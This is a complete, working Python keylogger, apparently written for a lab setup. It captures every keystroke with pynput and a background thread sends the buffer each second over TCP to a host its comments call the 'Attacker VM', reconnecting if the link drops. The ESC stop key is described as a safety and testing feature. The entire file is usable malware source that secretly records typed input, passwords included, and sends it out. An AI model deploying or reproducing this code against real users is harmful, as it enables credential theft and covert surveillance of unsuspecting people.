#!/usr/bin/env python3
from pynput import keyboard
import threading
import time
import socket

# Attacker VM details
TARGET_IP = "192.168.56.103"
TARGET_PORT = 5000

# Keyboard input buffer
buffer = []

# Lock for thread-safe operations
lock = threading.Lock()

# Socket connection
sock = None

def connect_to_target():
    global sock
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.connect((TARGET_IP, TARGET_PORT))
        print(f"Connected to {TARGET_IP}:{TARGET_PORT}")
        return True
    except Exception as e:
        print(f"Connection failed: {e}")
        return False

def send_buffer_to_target():
    while True:
        time.sleep(1)
        with lock:
            if buffer and sock:
                try:
                    data = "".join(buffer)
                    sock.sendall(data.encode('utf-8'))
                    buffer.clear()
                except Exception as e:
                    print(f"Error sending data: {e}")
                    # Attempt to reconnect
                    try:
                        sock.close()
                    except:
                        pass
                    connect_to_target()

def on_press(key):
    try:
        char = key.char  # normal character keys
    except AttributeError:
        char = f"[{key.name}]"  # special keys like space, enter, shift, ctrl
    with lock:
        buffer.append(char)

def on_release(key):
    # Program killed if esc key pressed
    #built in for safety and testing reasons
    if key == keyboard.Key.esc:
        with lock:
            if buffer and sock:
                try:
                    data = "".join(buffer)
                    sock.sendall(data.encode('utf-8'))
                except Exception as e:
                    print(f"Error sending final data: {e}")
        # Clean up
        if sock:
            sock.close()
        return False

def main():
    # Establish connection to Attacker VM
    if not connect_to_target():
        print("Connection failed. Exiting.")
        return

    # Thread to periodically send data to Attacker
    sender = threading.Thread(target=send_buffer_to_target, daemon=True)
    sender.start()
    #daemon = true so program runs even in background

    # Start listening to keyboard
    with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
        print("Keylogger started. Press ESC to stop.")
        listener.join()

if __name__ == "__main__":
    main()
